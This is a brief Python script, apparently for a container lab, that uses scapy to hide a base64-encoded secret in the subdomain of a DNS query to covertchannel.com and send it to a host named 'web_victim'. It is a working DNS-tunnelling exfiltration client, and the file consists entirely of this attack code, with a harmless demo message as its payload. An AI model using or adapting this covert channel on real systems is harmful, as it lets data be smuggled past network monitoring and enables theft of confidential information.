import base64
from scapy.all import IP, UDP, DNS, DNSQR, send

# Target is the name of the victim container
TARGET_DNS_IP = 'web_victim' 
TARGET_DOMAIN = 'covertchannel.com'

def dns_exfil_client(secret_msg):
    encoded_msg = base64.b64encode(secret_msg.encode('utf-8')).decode('utf-8').strip('=')
    qname = f"{encoded_msg}.{TARGET_DOMAIN}"

    packet = IP(dst=TARGET_DNS_IP) / UDP(dport=53) / DNS(rd=1, qd=DNSQR(qname=qname, qtype='A'))

    print(f"[+] Sending DNS Tunnel Query for: {qname}")
    send(packet, verbose=0)

if __name__ == '__main__':
    dns_exfil_client('Secret data: Project is a success!')